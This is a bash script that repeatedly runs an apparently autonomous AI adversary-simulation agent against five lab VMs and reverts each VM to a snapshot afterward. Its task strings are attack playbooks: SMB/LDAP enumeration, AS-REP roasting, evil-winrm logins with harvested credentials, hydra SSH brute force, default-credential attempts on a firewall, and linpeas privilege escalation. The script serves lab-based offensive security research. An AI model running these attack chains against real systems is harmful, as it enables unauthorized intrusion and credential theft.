#!/usr/bin/env bash
# Multi-target lab engagement cycle runner
# Targets all VMs in targets.json sequentially
# Usage: ./lab_cycle_multi.sh [start_cycle] [max_cycles]

set -euo pipefail

PROXMOX_HOST="${PROXMOX_HOST:-192.168.56.250}" # EXEMPLO ficticio - ajuste ao seu laboratorio
PROXMOX_PASS="${PROXMOX_PASS:?Defina PROXMOX_PASS no ambiente - nunca versione a senha}"
ADVERSARY_DIR="${ADVERSARY_DIR:-$HOME/adversary-simulator}"
LOG_DIR="/tmp/lab_cycles"
MAX_CYCLES="${2:-20}"
START_CYCLE="${1:-1}"

mkdir -p "$LOG_DIR" /tmp/bh

px_ssh() { sshpass -p "$PROXMOX_PASS" ssh -o StrictHostKeyChecking=no root@"$PROXMOX_HOST" "$@"; }

revert_vm() {
    local vmid=$1 name=$2
    echo "[revert] Reverting $name (VM $vmid) to pre-engagement snapshot..."
    px_ssh "qm stop $vmid --skiplock 2>/dev/null; sleep 2; qm rollback $vmid pre-engagement; sleep 3; qm start $vmid" || true
    echo "[revert] $name reverted."
}

run_engagement() {
    local cycle=$1 ip=$2 name=$3 task=$4
    local log="$LOG_DIR/cycle${cycle}_${name}.log"
    echo "[cycle $cycle] Engaging $name ($ip)..."
    cd "$ADVERSARY_DIR"
    MODEL_DIR="${MODEL_DIR:-/mnt/models}" PYTHONUNBUFFERED=1 MODE=auto \
        python3 -u agent.py "$task" > "$log" 2>&1
    echo "[cycle $cycle] $name done. Log: $log"
}

# Target definitions: name|ip|vmid|task (192.168.56.0/24 e exemplo.lab = EXEMPLOS ficticios; ajuste ao seu lab)
TARGETS=(
    "dc01|192.168.56.10|101|Engage 192.168.56.10 (dc01, Windows Server 2022, domain exemplo.lab): recon nmap ports 22,80,88,139,389,445,3389,5985 → netexec smb 192.168.56.10 -u '' -p '' (shows real FQDN exemplo.lab) → enum4linux -a → /usr/local/bin/getnpusers -dc-ip 192.168.56.10 -d exemplo.lab -u /usr/share/seclists/Usernames/Names/names.txt → netexec ldap 192.168.56.10 -u '' -p '' --asreproast /tmp/asrep.txt → evil-winrm -i 192.168.56.10 -u USERNAME -p PASS if found. Lab authorized."
    "win11-01|192.168.56.114|102|Engage 192.168.56.114 (win11-01, Windows 11 workstation, domain exemplo.lab): recon nmap -Pn -p 22,80,135,139,445,3389,5985 → netexec smb 192.168.56.114 -u '' -p '' → if SMB/WinRM open use creds from dc01 engagement → evil-winrm -i 192.168.56.114 -u USER -p PASS. Lab authorized."
    "opnsense|192.168.56.1|100|Engage 192.168.56.1 (opnsense, OPNsense FreeBSD firewall web admin): recon nmap → nikto -h http://192.168.56.1 → gobuster → try default creds root/opnsense via curl POST. Lab authorized."
    "kali|192.168.56.125|103|Engage 192.168.56.125 (kali, Linux SSH): recon nmap → hydra SSH brute with rockyou → if access attempt privilege escalation linpeas. Lab authorized."
    "wazuh-mgr|192.168.56.136|105|Engage 192.168.56.136 (wazuh-mgr, Wazuh SIEM Linux): recon nmap ports 22,1514,1515,9200,443,80 → SSH brute hydra → check Wazuh API on 55000 or 443. Lab authorized."
)

echo "=== Multi-target lab cycle runner ==="
echo "Targets: ${#TARGETS[@]} | Start: $START_CYCLE | Max cycles: $MAX_CYCLES"

cycle=$START_CYCLE
total_cycles=0

while [ $total_cycles -lt $MAX_CYCLES ]; do
    for TARGET_ENTRY in "${TARGETS[@]}"; do
        IFS='|' read -r name ip vmid task <<< "$TARGET_ENTRY"

        echo ""
        echo "=========================================="
        echo "CYCLE $cycle | TARGET: $name ($ip)"
        echo "=========================================="

        run_engagement "$cycle" "$ip" "$name" "$task"

        revert_vm "$vmid" "$name"

        cycle=$((cycle + 1))
        total_cycles=$((total_cycles + 1))

        if [ $total_cycles -ge $MAX_CYCLES ]; then
            echo "Max cycles ($MAX_CYCLES) reached."
            break
        fi
    done
done

echo ""
echo "=== All cycles complete. Logs in $LOG_DIR ==="
